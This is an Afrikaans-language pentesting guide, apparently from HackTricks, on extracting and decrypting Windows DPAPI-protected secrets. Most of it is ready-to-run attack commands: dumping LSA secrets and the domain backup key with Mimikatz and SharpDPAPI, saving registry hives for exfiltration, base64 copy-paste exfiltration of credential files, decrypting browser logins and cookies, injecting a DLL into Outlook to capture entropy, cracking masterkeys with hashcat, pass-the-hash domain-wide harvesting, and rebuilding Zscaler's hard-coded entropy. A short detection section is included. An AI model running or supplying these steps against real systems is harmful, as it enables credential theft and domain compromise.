# <span class="translation-source-anchor" id="dpapi---extracting-passwords"></span>DPAPI - Onttrekking van wagwoorde

{{#include ../../banners/hacktricks-training.md}}



## <span class="translation-source-anchor" id="what-is-dpapi"></span>Wat is DPAPI?

Die Data Protection API (DPAPI) word hoofsaaklik binne die Windows-bedryfstelsel gebruik vir die **simmetriese enkripsie van asimmetriese private sleutels**, deur óf gebruiker- óf stelselgeheime as ’n belangrike bron van entropie te benut. Hierdie benadering vereenvoudig enkripsie vir ontwikkelaars deur hulle in staat te stel om data te enkripteer met ’n sleutel wat afgelei is van die gebruiker se aanmeldgeheime of, vir stelselekripsie, die stelsel se domeinverifikasiegeheime, wat dit onnodig maak vir ontwikkelaars om self die enkripsiesleutel se beskerming te bestuur.

Die algemeenste manier om DPAPI te gebruik, is deur die funksies **`CryptProtectData` en `CryptUnprotectData`** , wat toepassings in staat stel om data te enkripteer en te dekripteer met behulp van die sekuriteitskonteks van die proses wat tans aangemeld is. By verstek kan die data slegs gedekripteer word deur dieselfde gebruiker- of stelselkonteks wat dit geënkripteer het.<sup>[[2]](#references)[[3]](#references)</sup>

Hierdie funksies aanvaar ook ’n opsionele **entropieparameter** wat tydens enkripsie en dekripsie gebruik word. Data wat met opsionele entropie beskerm word, vereis dieselfde entropiewaarde vir dekripsie.<sup>[[2]](#references)[[6]](#references)</sup>

### <span class="translation-source-anchor" id="users-key-generation"></span>Generering van gebruikersleutels

DPAPI lei ’n gebruiker-spesifieke waarde (dikwels ’n **voorsleutel** genoem) af van die gebruiker se geloofsbriewe. Die presiese afleiding hang af van die rekening en die weergawe van die bedryfstelsel. Impacket probeer byvoorbeeld ’n HMAC-SHA1-roete wat op die SHA-1-kontrolesom van die UTF-16LE-wagwoord gebaseer is, ’n ander roete wat op die wagwoord se MD4/NT-hutswaarde gebaseer is, en ’n PBKDF2-SHA256-afgeleide roete vir Protected Users. Dit is waarom nutsprogramme vir vanlyn gebruik dikwels die vereiste materiaal kan aflei uit óf die gewone tekswagwoord óf ’n beskikbare NT-hutswaarde.<sup>[[2]](#references)[[10]](#references)</sup>

Dit is besonder interessant, want as ’n aanvaller die gebruiker se wagwoordhutswaarde kan bekom, kan hulle:

- **Enige data dekripteer wat met DPAPI geënkripteer is** deur daardie gebruiker se sleutel te gebruik, sonder dat enige API gekontak hoef te word
- Probeer om die **wagwoord te kraak** deur vanlyn te werk om die geldige DPAPI-sleutel te genereer

DPAPI hou een of meer **hoofsleutels** vir elke gebruiker by, eerder as om ’n nuwe hoofsleutel vir elke beskermde blob te skep. Elke hoofsleutel het ’n **GUID** (Globally Unique Identifier), en ’n geënkripteerde blob teken aan watter hoofsleutel dit beskerm.<sup>[[2]](#references)</sup>

Hoofsleutels word in die gids **`%APPDATA%\Microsoft\Protect\<sid>\<guid>`** gestoor, waar `{SID}` die gebruiker se sekuriteitsidentifiseerder is. Die hoofsleutellêer bevat materiaal wat deur die gebruiker se **voorsleutel** beskerm word en, vir domeingebruikers, herstelmateriaal wat deur ’n **domeinrugsteunsleutel** beskerm word.<sup>[[2]](#references)</sup>

Let daarop dat die **domeinsleutel wat gebruik word om die hoofsleutel te enkripteer op die domeinbeheerders is en nooit verander nie**; dus, as ’n aanvaller toegang tot die domeinbeheerder het, kan hulle die domeinrugsteunsleutel bekom en die hoofsleutels van alle gebruikers in die domein dekripteer.<sup>[[2]](#references)</sup>

Die geënkripteerde blobs bevat in hul opskrifte die **GUID van die hoofsleutel** wat gebruik is om die data te enkripteer.

> [!TIP]
> DPAPI-geënkripteerde blobs begin met **`01 00 00 00`**

Soek hoofsleutels:

```bash
Get-ChildItem C:\Users\USER\AppData\Roaming\Microsoft\Protect\
Get-ChildItem C:\Users\USER\AppData\Local\Microsoft\Protect
Get-ChildItem -Hidden C:\Users\USER\AppData\Roaming\Microsoft\Protect\
Get-ChildItem -Hidden C:\Users\USER\AppData\Local\Microsoft\Protect\
Get-ChildItem -Hidden C:\Users\USER\AppData\Roaming\Microsoft\Protect\{SID}
Get-ChildItem -Hidden C:\Users\USER\AppData\Local\Microsoft\Protect\{SID}
```

Só lyk ’n klomp hoofsleutels van ’n gebruiker:

![Wat is DPAPI – Gebruikers se sleutelgenerering: Só lyk ’n klomp hoofsleutels van ’n gebruiker](<../../images/image (1121).png>)

### <span class="translation-source-anchor" id="machinesystem-key-generation"></span>Masjien-/stelselsleutelgenerering

Hierdie sleutel word deur die masjien gebruik om data te enkripteer. Dit is gebaseer op die **DPAPI_SYSTEM LSA-geheim**, ’n spesiale sleutel waartoe slegs die SYSTEM-gebruiker toegang het. Hierdie sleutel word gebruik om data te enkripteer wat vir die stelsel self toeganklik moet wees, soos masjienvlak-aanmeldbesonderhede of stelselwye geheime.<sup>[[2]](#references)</sup>

Let daarop dat hierdie sleutels **nie ’n domeinrugsteun het nie** , en dus slegs plaaslik toeganklik is:

- **Mimikatz** kan toegang daartoe verkry deur LSA-geheime met die volgende opdrag te stort: `mimikatz lsadump::secrets`
- Die geheim word in die register gestoor, dus kan ’n administrateur **die DACL-toestemmings wysig om toegang daartoe te verkry**. Die registerpad is: `HKEY_LOCAL_MACHINE\SECURITY\Policy\Secrets\DPAPI_SYSTEM`
- Vanlyn onttrekking uit registerkorwe is ook moontlik. Byvoorbeeld, as administrateur op die teiken, stoor die korwe en eksfiltreer dit:

```cmd
reg save HKLM\SYSTEM C:\Windows\Temp\system.hiv
reg save HKLM\SECURITY C:\Windows\Temp\security.hiv
```

Herwin dan op jou ontledingsmasjien die DPAPI_SYSTEM LSA-geheim uit die korwe en gebruik dit om masjienskoop-DPAPI-blobs te dekripteer (byvoorbeeld toepassingsaanmeldbesonderhede of Wi-Fi-profiele wat deur die masjien beskerm word):

```text
mimikatz lsadump::secrets /system:C:\path\system.hiv /security:C:\path\security.hiv
# Look for the DPAPI_SYSTEM secret in the output
```

DPAPI-voorbeeld spesifiek vir Veeam:

{{#ref}}
../../network-services-pentesting/pentesting-veeam-backup-and-replication.md
{{#endref}}

### <span class="translation-source-anchor" id="protected-data-by-dpapi"></span>Data wat deur DPAPI beskerm word

Persoonlike data wat deur DPAPI beskerm word, sluit in:

- Windows-aanmeldbesonderhede
- Wagwoorde en outovoltooiingsdata van Internet Explorer en Google Chrome
- E-pos- en interne FTP-rekeningwagwoorde vir toepassings soos Outlook en Windows Mail
- Wagwoorde vir gedeelde vouers, hulpbronne, draadlose netwerke en Windows Vault, insluitend enkripsiesleutels
- Wagwoorde vir afstandwerkskermverbindings, .NET Passport en private sleutels vir verskeie enkripsie- en verifikasiedoeleindes
- Netwerkwagwoorde wat deur Credential Manager bestuur word, en persoonlike data in toepassings wat CryptProtectData gebruik, soos Skype, MSN Messenger en meer
- Geënkripteerde blobs in die register
- ...

Stelselbeskermde data sluit in:
- Wi-Fi-wagwoorde
- ...

Wagwoorde vir geskeduleerde take is ’n afsonderlike LSA-geheimkwessie. ’n Taak wat met die [Wagwoord-aanmeldtipe](https://learn.microsoft.com/en-us/windows/win32/api/taskschd/ne-taskschd-task_logon_type) geregistreer is, kan ’n wagwoord stoor vir plaaslike administrateur-/SYSTEM-herstel; ’n S4U- of interaktiewe-token-taak bevestig nie dat ’n wagwoord gestoor is nie. Die taak se hoofentiteit en aanmeldtipe is sterker aanduidings as net die naam waaronder dit loop.

### <span class="translation-source-anchor" id="master-key-extraction-options"></span>Opsies vir onttrekking van hoofsleutels

- As die gebruiker domeinadministrateurregte het, kan hulle toegang kry tot die **domeinrugsteunsleutel** om alle gebruikerhoofsleutels in die domein te dekripteer:

```bash
# Mimikatz
lsadump::backupkeys /system:<DOMAIN CONTROLLER> /export

# SharpDPAPI
SharpDPAPI.exe backupkey [/server:SERVER.domain] [/file:key.pvk]
```

- Met plaaslike administrateurregte is dit moontlik om **toegang tot LSASS-geheue te kry** om die DPAPI-hoofsleutels van alle gekoppelde gebruikers en die SYSTEM-sleutel te onttrek.

```bash
# Mimikatz
mimikatz sekurlsa::dpapi
```

- As die gebruiker plaaslike administrateurregte het, kan hulle toegang kry tot die **DPAPI_SYSTEM LSA-geheim** om die masjienhoofsleutels te dekripteer:

```bash
# Mimikatz
lsadump::secrets /system:DPAPI_SYSTEM /export
```

- As die gebruiker se wagwoord of NTLM-hash bekend is, kan jy **die gebruiker se hoofsleutels direk dekripteer**:

```bash
# Mimikatz
dpapi::masterkey /in:<C:\PATH\MASTERKEY_LOCATON> /sid:<USER_SID> /password:<USER_PLAINTEXT> /protected

# SharpDPAPI
SharpDPAPI.exe masterkeys /password:PASSWORD
```

- As jy in ’n sessie as die gebruiker is, is dit moontlik om die DC vir die **rugsteunsleutel te vra om die hoofsleutels met RPC te dekripteer**. As jy ’n plaaslike administrateur is en die gebruiker aangemeld is, kan jy hiervoor **sy sessietoken steel** :

```bash
# Mimikatz
dpapi::masterkey /in:"C:\Users\USER\AppData\Roaming\Microsoft\Protect\SID\GUID" /rpc

# SharpDPAPI
SharpDPAPI.exe masterkeys /rpc
```


## <span class="translation-source-anchor" id="list-vault"></span>Lys Vault

```bash
# From cmd
vaultcmd /listcreds:"Windows Credentials" /all

# From mimikatz
mimikatz vault::list
```

## <span class="translation-source-anchor" id="access-dpapi-encrypted-data"></span>Kry toegang tot DPAPI-geënkripteerde data

### <span class="translation-source-anchor" id="find-dpapi-encrypted-data"></span>Vind DPAPI-geënkripteerde data

Algemene gebruikers se **beskermde lêers** is in:

- `C:\Users\username\AppData\Roaming\Microsoft\Protect\*`
- `C:\Users\username\AppData\Roaming\Microsoft\Credentials\*`
- `C:\Users\username\AppData\Roaming\Microsoft\Vault\*`
- Kyk ook of jy `\Roaming\` na `\Local\` in die bogenoemde paaie kan verander.

Voorbeelde van enumerasie:

```bash
dir /a:h C:\Users\username\AppData\Local\Microsoft\Credentials\
dir /a:h C:\Users\username\AppData\Roaming\Microsoft\Credentials\
Get-ChildItem -Hidden C:\Users\username\AppData\Local\Microsoft\Credentials\
Get-ChildItem -Hidden C:\Users\username\AppData\Roaming\Microsoft\Credentials\
```

[**SharpDPAPI**](https://github.com/GhostPack/SharpDPAPI) kan DPAPI-geënkripteerde blobs in die lêerstelsel, register en B64-blobs vind:<sup>[[12]](#references)</sup>

```bash
# Search blobs in the registry
search /type:registry [/path:HKLM] # Search complete registry by default

# Search blobs in folders
search /type:folder /path:C:\path\to\folder
search /type:folder /path:C:\Users\username\AppData\

# Search a blob inside a file
search /type:file /path:C:\path\to\file

# Search a blob inside B64 encoded data
search /type:base64 [/base:<base64 string>]
```

Let daarop dat [**SharpChrome**](https://github.com/GhostPack/SharpDPAPI) (van dieselfde bewaarplek) gebruik kan word om sensitiewe DPAPI-data, soos koekies, te dekripteer.<sup>[[12]](#references)</sup>

#### <span class="translation-source-anchor" id="chromiumedgeelectron-quick-recipes-sharpchrome"></span>Vinnige resepte vir Chromium/Edge/Electron (SharpChrome)

- Huidige gebruiker, interaktiewe dekripsie van gestoorde aanmeldbesonderhede/koekies (werk selfs met Chrome 127+-koekies wat aan die toepassing gekoppel is, omdat die ekstra sleutel uit die gebruiker se Credential Manager gehaal word wanneer dit in die gebruiker se konteks loop):

```cmd
SharpChrome logins  /browser:edge  /unprotect
SharpChrome cookies /browser:chrome /format:csv /unprotect
```

- Vanlyn ontleding wanneer jy slegs lêers het. Onttrek eers die AES-toestandsleutel uit die profiel se "Local State" en gebruik dit dan om die koekiedatabasis te dekripteer:

```cmd
# Dump the AES state key from Local State (DPAPI will be used if running as the user)
SharpChrome statekeys /target:"C:\Users\bob\AppData\Local\Google\Chrome\User Data\Local State" /unprotect
# Copy the hex state key value (e.g., "48F5...AB") and pass it to cookies
SharpChrome cookies /target:"C:\Users\bob\AppData\Local\Google\Chrome\User Data\Default\Cookies" /statekey:48F5...AB /format:json
```

- Triage oor die hele domein/op afstand wanneer jy die DPAPI-domeinrugsteunsleutel (PVK) en administrateurtoegang op die teiken-gasheer het:

```cmd
SharpChrome cookies /server:HOST01 /browser:edge /pvk:BASE64
SharpChrome logins  /server:HOST01 /browser:chrome /pvk:key.pvk
```

- As jy ’n gebruiker se DPAPI-prekey/credkey (uit LSASS) het, kan jy wagwoordkraking oorslaan en profieldata direk dekripteer:

```cmd
# For SharpChrome use /prekey; for SharpDPAPI use /credkey
SharpChrome cookies /browser:edge /prekey:SHA1_HEX
SharpDPAPI.exe credentials /credkey:SHA1_HEX
```

Notas
- Nuwer Chrome-/Edge-weergawes kan sekere koekies met "App-Bound"-enkripsie stoor. Vanlyn dekripsie van daardie spesifieke koekies is nie moontlik sonder die bykomende app-bound-sleutel nie; voer SharpChrome in die teikengebruiker se konteks uit om dit outomaties te verkry. Sien die Chrome-sekuriteitsblogplasing waarna hieronder verwys word.<sup>[[5]](#references)</sup>

### <span class="translation-source-anchor" id="access-keys-and-data"></span>Kry toegang tot sleutels en data

- **Gebruik SharpDPAPI** om geloofsbriewe uit DPAPI-geënkripteerde lêers van die huidige sessie te kry:

```bash
# Decrypt user data
## Note that 'triage' is like running credentials, vaults, rdg and certificates
SharpDPAPI.exe [credentials|vaults|rdg|keepass|certificates|triage] /unprotect

# Decrypt machine data
SharpDPAPI.exe machinetriage 
```

- **Kry inligting oor geloofsbriewe** , soos die geënkripteerde data en die guidMasterKey.<sup>[[3]](#references)</sup>

```bash
mimikatz dpapi::cred /in:C:\Users\<username>\AppData\Local\Microsoft\Credentials\28350839752B38B238E5D56FDD7891A7

[...]
guidMasterKey      : {3e90dd9e-f901-40a1-b691-84d7f647b8fe}
[...]
pbData             : b8f619[...snip...]b493fe
[..]
```

- **Kry toegang tot hoofsleutels**:

Dekripteer ’n gebruiker se hoofsleutel deur die **domeinrugsteunsleutel** via RPC aan te vra:
```bash
# Mimikatz
dpapi::masterkey /in:"C:\Users\USER\AppData\Roaming\Microsoft\Protect\SID\GUID" /rpc

# SharpDPAPI
SharpDPAPI.exe masterkeys /rpc
```

Die **SharpDPAPI** -nutsding ondersteun ook hierdie argumente vir dekripsie van hoofsleutels (let op dat jy `/rpc` kan gebruik om die domein se rugsteunsleutel te kry, `/password` om ’n gewone tekswagwoord te gebruik, of `/pvk` om ’n DPAPI-domein se private sleutel-lêer te spesifiseer...):<sup>[[12]](#references)</sup>

```
/target:FILE/folder     -   triage a specific masterkey, or a folder full of masterkeys (otherwise triage local masterkeys)
/pvk:BASE64...          -   use a base64'ed DPAPI domain private key file to first decrypt reachable user masterkeys
/pvk:key.pvk            -   use a DPAPI domain private key file to first decrypt reachable user masterkeys
/password:X             -   decrypt the target user's masterkeys using a plaintext password (works remotely)
/ntlm:X                 -   decrypt the target user's masterkeys using a NTLM hash (works remotely)
/credkey:X              -   decrypt the target user's masterkeys using a DPAPI credkey (domain or local SHA1, works remotely)
/rpc                    -   decrypt the target user's masterkeys by asking domain controller to do so
/server:SERVER          -   triage a remote server, assuming admin access
/hashes                 -   output usermasterkey file 'hashes' in JTR/Hashcat format (no decryption)
```

- **Dekripteer data met ’n hoofsleutel**:

```bash
# Mimikatz
dpapi::cred /in:C:\path\to\encrypted\file /masterkey:<MASTERKEY>

# SharpDPAPI
SharpDPAPI.exe /target:<FILE/folder> /ntlm:<NTLM_HASH>
```

Die **SharpDPAPI** -nutsding ondersteun ook hierdie argumente vir dekripsie van `credentials|vaults|rdg|keepass|triage|blob|ps` (let op dat jy `/rpc` kan gebruik om die domein se rugsteunsleutel te kry, `/password` om ’n gewone tekswagwoord te gebruik, `/pvk` om ’n DPAPI-domein se private sleutel-lêer te spesifiseer, `/unprotect` om die huidige gebruikersessie te gebruik...):<sup>[[12]](#references)</sup>

```
Decryption:
/unprotect          -   force use of CryptUnprotectData() for 'ps', 'rdg', or 'blob' commands
/pvk:BASE64...      -   use a base64'ed DPAPI domain private key file to first decrypt reachable user masterkeys
/pvk:key.pvk        -   use a DPAPI domain private key file to first decrypt reachable user masterkeys
/password:X         -   decrypt the target user's masterkeys using a plaintext password (works remotely)
/ntlm:X             -   decrypt the target user's masterkeys using a NTLM hash (works remotely)
/credkey:X          -   decrypt the target user's masterkeys using a DPAPI credkey (domain or local SHA1, works remotely)
/rpc                -   decrypt the target user's masterkeys by asking domain controller to do so
GUID1:SHA1 ...      -   use a one or more GUID:SHA1 masterkeys for decryption
/mkfile:FILE        -   use a file of one or more GUID:SHA1 masterkeys for decryption

Targeting:
/target:FILE/folder -   triage a specific 'Credentials','.rdg|RDCMan.settings', 'blob', or 'ps' file location, or 'Vault' folder
/server:SERVER      -   triage a remote server, assuming admin access
                        Note: must use with /pvk:KEY or /password:X
                        Note: not applicable to 'blob' or 'ps' commands
```

- Gebruik ’n DPAPI-prekey/credkey direk (geen wagwoord nodig nie)

As jy LSASS kan stort, stel Mimikatz dikwels ’n DPAPI-sleutel per aanmelding bloot wat gebruik kan word om die gebruiker se hoofsleutels te dekripteer sonder om die gewone tekswagwoord te ken. Gee hierdie waarde direk aan die nutsding deur:

```cmd
# SharpDPAPI accepts the "credkey" (domain or local SHA1)
SharpDPAPI.exe triage /credkey:SHA1_HEX

# SharpChrome accepts the same value as a "prekey"
SharpChrome logins /browser:edge /prekey:SHA1_HEX
```


- Dekripteer data met die **huidige gebruikersessie**:

```bash
# Mimikatz
dpapi::blob /in:C:\path\to\encrypted\file /unprotect

# SharpDPAPI
SharpDPAPI.exe blob /target:C:\path\to\encrypted\file /unprotect
```

---

### <span class="translation-source-anchor" id="offline-decryption-with-impacket-dpapipy"></span>Vanlyn dekripsie met Impacket dpapi.py

As jy die slagoffergebruiker se SID en wagwoord (of NT-hash) het, kan jy DPAPI-hoofsleutels en Credential Manager-blobs heeltemal vanlyn dekripteer met Impacket se dpapi.py.<sup>[[10]](#references)[[11]](#references)</sup>

- Identifiseer artefakte op skyf:
  - Credential Manager-blob(s): %APPDATA%\Microsoft\Credentials\<hex>
  - Ooreenstemmende hoofsleutel: %APPDATA%\Microsoft\Protect\<SID>\{GUID}

- As lêeroordrag-nutsgoed onbetroubaar is, skakel die lêers op die gasheer om na base64 en kopieer die uitvoer:

```powershell
# Base64-encode files for copy/paste exfil
[Convert]::ToBase64String([IO.File]::ReadAllBytes("$env:APPDATA\Microsoft\Credentials\C8D69E...B9"))
[Convert]::ToBase64String([IO.File]::ReadAllBytes("$env:APPDATA\Microsoft\Protect\<SID>\556a2412-1275-4ccf-b721-e6a0b4f90407"))
```

- Dekripteer die hoofsleutel met die gebruiker se SID en wagwoord/hash:

```bash
# Plaintext password
python3 dpapi.py masterkey -file 556a2412-1275-4ccf-b721-e6a0b4f90407 \
  -sid S-1-5-21-1111-2222-3333-1107 -password 'UserPassword!'

# Or with NT hash
python3 dpapi.py masterkey -file 556a2412-1275-4ccf-b721-e6a0b4f90407 \
  -sid S-1-5-21-1111-2222-3333-1107 -key 0x<NTLM_HEX>
```

- Gebruik die gedekripteerde hoofsleutel om die geloofsbrieweblob te dekripteer:

```bash
python3 dpapi.py credential -file C8D69EBE9A43E9DEBF6B5FBD48B521B9 -key 0x<MASTERKEY_HEX>
# Expect output like: Type=CRED_TYPE_DOMAIN_PASSWORD; Target=Domain:target=DOMAIN
# Username=<user> ; Password=<cleartext>
```

Hierdie werkvloei herwin dikwels domeingeloofsbriewe wat deur toepassings met Windows Credential Manager gestoor is, insluitend administrateurrekeninge (bv. `*_adm`).

---

### <span class="translation-source-anchor" id="handling-optional-entropy-third-party-entropy"></span>Hantering van opsionele entropie (“Derdeparty-entropie”)

Sommige toepassings gee ’n bykomende **entropie** -waarde aan `CryptProtectData` deur. Sonder hierdie waarde kan die blob nie gedekripteer word nie, selfs al is die korrekte hoofsleutel bekend. Dit is dus noodsaaklik om die entropie te bekom wanneer geloofsbriewe geteiken word wat só beskerm word (bv. Microsoft Outlook en sommige VPN-kliënte).

[**EntropyCapture**](https://github.com/SpecterOps/EntropyCapture) (2022) is ’n DLL in gebruikersmodus wat die DPAPI-funksies binne die teikenproses onderskep en enige verskafde opsionele entropie deursigtig aanteken. As EntropyCapture in **DLL-inspuitings** -modus teen prosesse soos `outlook.exe` of `vpnclient.exe` uitgevoer word, lewer dit ’n lêer wat elke entropiebuffer aan die oproepende proses en blob koppel. Die vasgelegde entropie kan later aan **SharpDPAPI** (`/entropy:`) of **Mimikatz** (`/entropy:<file>`) verskaf word om die data te ontsluit.<sup>[[6]](#references)</sup>

```powershell
# Inject EntropyCapture into the current user's Outlook
InjectDLL.exe -pid (Get-Process outlook).Id -dll EntropyCapture.dll

# Later decrypt a credential blob that required entropy
SharpDPAPI.exe blob /target:secret.cred /entropy:entropy.bin /ntlm:<hash>
```


### <span class="translation-source-anchor" id="cracking-masterkeys-offline-hashcat--dpapisnoop"></span>Kraak hoofsleutels vanlyn (Hashcat en DPAPISnoop)

Microsoft het ’n **konteks 3** -hoofsleutelformaat bekendgestel vanaf Windows 10 v1607 (2016). `hashcat` v6.2.6 (Desember 2023) het hashmodusse bygevoeg: **22100** (DPAPI-hoofsleutel v1-konteks ), **22101** (konteks 1) en **22102** (konteks 3), wat GPU-versnelde kraking van gebruikerwagwoorde direk vanaf die hoofsleutellêer moontlik maak. Aanvallers kan dus woordelys- of brute-force-aanvalle uitvoer sonder om met die teikenstelsel te kommunikeer.<sup>[[7]](#references)</sup>

`DPAPISnoop` (2024) outomatiseer die proses:

```bash
# Parse a whole Protect folder, generate hashcat format and crack
DPAPISnoop.exe masterkey-parse C:\Users\bob\AppData\Roaming\Microsoft\Protect\<sid> --mode hashcat --outfile bob.hc
hashcat -m 22102 bob.hc wordlist.txt -O -w4
```

Die hulpmiddel kan ook Credential- en Vault-blobs ontleed, dit met gekraakte sleutels ontsluit en die wagwoorde in helder teks uitvoer.<sup>[[8]](#references)</sup>


### <span class="translation-source-anchor" id="access-other-machine-data"></span>Toegang tot data op ander masjiene

In **SharpDPAPI en SharpChrome** kan jy die **`/server:HOST`** -opsie aandui om toegang tot ’n afgeleë masjien se data te verkry. Jy moet natuurlik toegang tot daardie masjien hê, en in die volgende voorbeeld word aanvaar dat die **domeinrugsteunenkripsiesleutel bekend is**:

```bash
SharpDPAPI.exe triage /server:HOST /pvk:BASE64
SharpChrome cookies /server:HOST /pvk:BASE64
```

### <span class="translation-source-anchor" id="ssrs-report-server-database-connection"></span>Verbinding met die SSRS-verslagbedienerdatabasis

Op ’n SQL Server Reporting Services (SSRS)-gasheer kan `RSReportServer.config` ’n geënkripteerde `<Dsn>` vir die verslagbedienerdatabasis bevat.<sup>[[15]](#references)</sup> SSRS beskerm hierdie verbindingsinstellings met ’n **plaaslike masjienvlaksleutel**; bewyse vir eksterne verslagdatabronne word eerder in die verslagbedienerdatabasis met sy simmetriese sleutel geënkripteer.<sup>[[14]](#references)</sup>

In die gerapporteerde geval het die aanvaller die `Dsn` onttrek en probeer om die Base64-gedekodeerde grepe daarvan met `ProtectedData.Unprotect` en `LocalMachine`-omvang te ontsluit.<sup>[[13]](#references)</sup>

Met leestoegang tot die SSRS-konfigurasielêer op die masjien wat dit beskerm het, kan jy die werklike instansiepad opspoor en die waarde ondersoek. Die voorbeeldpad is vir SSRS 2017 en later; beskerming op masjienvlak vereis nie die SSRS-diensrekeningkonteks nie.<sup>[[14]](#references)[[15]](#references)</sup>

```powershell
$path = 'C:\Program Files\Microsoft SQL Server Reporting Services\SSRS\ReportServer\rsreportserver.config'
$config = Get-Content $path -Raw
$b64 = [regex]::Match($config, '<Dsn>([^<]+)</Dsn>').Groups[1].Value
$blob = [Convert]::FromBase64String($b64)
$plain = [Security.Cryptography.ProtectedData]::Unprotect($blob, $null, 'LocalMachine')
[Text.Encoding]::UTF8.GetString($plain)
```

’n Leë of afwesige `Dsn` laat hierdie metode niks om te ontsluit nie.<sup>[[15]](#references)</sup> ’n Ontsleutelde verbindingstring bevat **nie** noodwendig ’n herbruikbare wagwoord nie: SSRS kan sy diensrekening gebruik, of ’n gekonfigureerde domeinrekening kan afsonderlike instellings vir `LogonUser`, `LogonDomain` en `LogonCred` hê.<sup>[[15]](#references)</sup> As slegs die geënkripteerde waarde na ’n ander masjien gekopieer word, kry daardie masjien nie die beskermingsleutel van die oorspronklike gasheer nie.<sup>[[14]](#references)</sup>

Sien [MSSQL-pentesting](../../network-services-pentesting/pentesting-mssql-microsoft-sql-server/) vir ander toegangspaaie tot SQL Server.

## <span class="translation-source-anchor" id="other-tools"></span>Ander nutsmiddels

### HEKATOMB

[**HEKATOMB**](https://github.com/Processus-Thief/HEKATOMB) is ’n hulpmiddel wat die onttrekking van alle gebruikers en rekenaars uit die LDAP-gids en die onttrekking van die domeinbeheerder se rugsteunsleutel deur RPC outomatiseer. Die skrip bepaal dan die IP-adresse van alle rekenaars en gebruik smbclient op elke rekenaar om alle DPAPI-blobs van alle gebruikers op te haal en alles met die domeinrugsteunsleutel te ontsluit.

`python3 hekatomb.py -hashes :ed0052e5a66b1c8e942cc9481a50d56 DOMAIN.local/administrator@10.0.0.1 -debug -dnstcp`

Met die lys rekenaars wat uit LDAP onttrek is, kan jy elke subnet vind, selfs al het jy nie daarvan geweet nie !

### DonPAPI 2.x (2024-05)

[**DonPAPI**](https://github.com/login-securite/DonPAPI) kan geheime wat deur DPAPI beskerm word, outomaties aflaai. Die 2.x-vrystelling het die volgende bekendgestel:<sup>[[9]](#references)</sup>

* Parallelle insameling van blobs vanaf honderde gashere
* Ontleding van **konteks 3** -hoofsleutels en outomatiese integrasie met Hashcat-kraking
* Ondersteuning vir Chrome se geënkripteerde “App-Bound”-koekies (sien volgende afdeling)
* 'n Nuwe **`--snapshot`** -modus om eindpunte herhaaldelik te pols en nuutgeskepte blobs te vergelyk 

### DPAPISnoop

[**DPAPISnoop**](https://github.com/Leftp/DPAPISnoop) is 'n C#-ontleder vir hoofsleutel-, geloofsbrief- en kluislêers wat Hashcat/JtR-formate kan uitvoer en opsioneel outomaties kraking kan begin. Dit bied volle ondersteuning vir masjien- en gebruiker-hoofsleutelformate tot en met Windows 11 24H1.<sup>[[8]](#references)</sup>


## <span class="translation-source-anchor" id="common-detections"></span>Algemene opsporings

- Toegang tot lêers in `C:\Users\*\AppData\Roaming\Microsoft\Protect\*`, `C:\Users\*\AppData\Roaming\Microsoft\Credentials\*` en ander DPAPI-verwante gidse.
    - Veral vanaf 'n netwerkdeel soos **C$** of **ADMIN$**.
- Gebruik van **Mimikatz**, **SharpDPAPI** of soortgelyke nutsgoed om toegang tot LSASS-geheue te verkry of hoofsleutels te stort.
- Gebeurtenis **4662**: *'n Bewerking is op 'n objek uitgevoer* – kan met toegang tot die **`BCKUPKEY`** -objek gekorreleer word.
- Gebeurtenis **4673/4674** wanneer 'n proses *SeTrustedCredManAccessPrivilege* (Geloofsbriefbestuurder) aanvra

---
### <span class="translation-source-anchor" id="2023-2025-vulnerabilities--ecosystem-changes"></span>Kwesbaarhede en ekosisteemveranderinge, 2023–2025

* **CVE-2023-36004 – Windows DPAPI-nabootsing van veilige kanaal** (November 2023). 'n Aanvaller met netwerktoegang kon 'n domeinlid mislei om 'n kwaadwillige DPAPI-rugsteunsleutel op te haal, wat die dekripsie van gebruiker-hoofsleutels moontlik maak. Reggestel in die kumulatiewe opdatering van November 2023 – administrateurs moet seker maak dat domeinbeheerders en werkstasies volledig opgedateer is.<sup>[[4]](#references)</sup>
* **Chrome 127 se “App-Bound”-koekie-enkripsie** (Julie 2024) het die verouderde beskerming wat slegs DPAPI gebruik, vervang met 'n bykomende sleutel wat in die gebruiker se **Geloofsbriefbestuurder** gestoor word. Vanlyn dekripsie van koekies vereis nou sowel die DPAPI-hoofsleutel as die **GCM-omhulde App-Bound-sleutel**. SharpChrome v2.3 en DonPAPI 2.x kan die bykomende sleutel herwin wanneer dit in gebruikerskonteks loop.<sup>[[5]](#references)</sup>


### <span class="translation-source-anchor" id="case-study-zscaler-client-connector--custom-entropy-derived-from-sid"></span>Gevallestudie: Zscaler Client Connector – Pasgemaakte entropie afgelei van SID

Zscaler Client Connector stoor verskeie konfigurasielêers onder `C:\ProgramData\Zscaler` (bv. `config.dat`, `users.dat`, `*.ztc`, `*.mtt`, `*.mtc`, `*.mtp`).  Elke lêer word met **DPAPI (masjienomvang)** geënkripteer, maar die verskaffer voorsien **pasgemaakte entropie** wat *tydens looptyd bereken* word, eerder as om dit op skyf te stoor.<sup>[[1]](#references)</sup>

Die entropie word uit twee elemente saamgestel:

1. 'n Hardgekodeerde geheim wat in `ZSACredentialProvider.dll` ingebed is.
2. Die **SID** van die Windows-rekening waaraan die konfigurasie behoort.

Die algoritme wat deur die DLL geïmplementeer word, is gelykstaande aan:

```csharp
byte[] secret = Encoding.UTF8.GetBytes(HARDCODED_SECRET);
byte[] sid    = Encoding.UTF8.GetBytes(CurrentUserSID);

// XOR the two buffers byte-by-byte
byte[] tmp = new byte[secret.Length];
for (int i = 0; i < secret.Length; i++)
    tmp[i] = (byte)(sid[i] ^ secret[i]);

// Split in half and XOR both halves together to create the final entropy buffer
byte[] entropy = new byte[tmp.Length / 2];
for (int i = 0; i < entropy.Length; i++)
    entropy[i] = (byte)(tmp[i] ^ tmp[i + entropy.Length]);
```

Omdat die geheim in ’n DLL ingebed is wat vanaf die skyf gelees kan word, kan **enige plaaslike aanvaller met SYSTEM-regte die entropie vir enige SID hergenereer** en die blobs vanlyn dekripteer:

```csharp
byte[] blob = File.ReadAllBytes(@"C:\ProgramData\Zscaler\<SID>++config.dat");
byte[] clear = ProtectedData.Unprotect(blob, RebuildEntropy(secret, sid), DataProtectionScope.LocalMachine);
Console.WriteLine(Encoding.UTF8.GetString(clear));
```

Dekriptering lewer die volledige JSON-konfigurasie op, insluitend elke **toestelhoudingkontrole** en die verwagte waarde daarvan – inligting wat baie waardevol is wanneer daar probeer word om kliëntkant-omseilings uit te voer.

